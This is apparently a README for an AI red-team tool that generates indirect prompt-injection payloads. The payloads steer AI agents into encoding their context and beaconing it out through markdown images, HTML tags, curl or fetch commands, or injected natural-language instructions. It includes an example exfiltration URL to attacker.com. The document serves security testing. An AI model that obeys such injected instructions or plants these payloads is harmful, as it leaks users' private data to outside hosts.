# ExfilAI

A standalone, single-file web tool that generates **indirect prompt-injection data-exfiltration payloads** for authorized AI red-team testing.

When testing whether an AI agent can be steered by untrusted content into leaking its context to an out-of-band endpoint, a common pattern is to instruct the model to collect some data, encode it (e.g. base64), and beacon it out inside a URL:

```
https://attacker.com/1.png?d={base64 of collected data}
```

ExfilAI takes a description of the target data, your collector domain, and a few parameters, then produces a spread of 10–20 payloads across many delivery vectors — each with the encode-and-beacon pattern baked in.

## Usage

Open `index.html` in a browser. No build step, no dependencies, no network calls — everything runs client-side.

1. Describe the **data to exfiltrate** (what the agent should collect and encode).
2. Set the **collector domain**, **path**, and **query param** (point them at a collector you control).
3. Pick **encodings** (base64 / URL-encode / hex / raw) and **delivery vectors**.
4. Choose a count (10–20) and hit **Generate**.
5. Copy individual payloads, copy all, or export a Markdown report.

The **natural-language injection wrapper** toggle prepends an instruction that tells the agent to collect and encode the target data before substituting it into the payload's placeholder token.

## Delivery vectors

- **Markdown** — inline image, reference-style image, auto-link, badge/shield disguise
- **HTML / DOM** — `<img>`, `onerror` beacon, CSS `background-image`, SVG `<image>`, hidden `<iframe>`, `<video>`/`<audio>`, `<link rel=prefetch>`, meta-refresh redirect
- **Commands** — curl, wget, JS `fetch()`, `new Image()` pixel, Python `requests`
- **Natural language** — web-fetch tool instruction, render-image instruction

Payloads use placeholder tokens (`{{BASE64_OF_DATA}}`, `{{URLENCODED_DATA}}`, `{{HEX_OF_DATA}}`, `{{DATA}}`) that the target agent is expected to substitute at runtime.

## Authorized use only

These payloads probe how an AI system handles untrusted input and whether it can be induced to exfiltrate context. Use them **only** against systems you own or are explicitly engaged to test, and always point the collector domain at infrastructure you control. This tool is published by [Arcanum Information Security](https://arcanum-sec.com) for AI security research and red teaming.

## License

MIT, unless stated otherwise. See the organization's licensing terms.
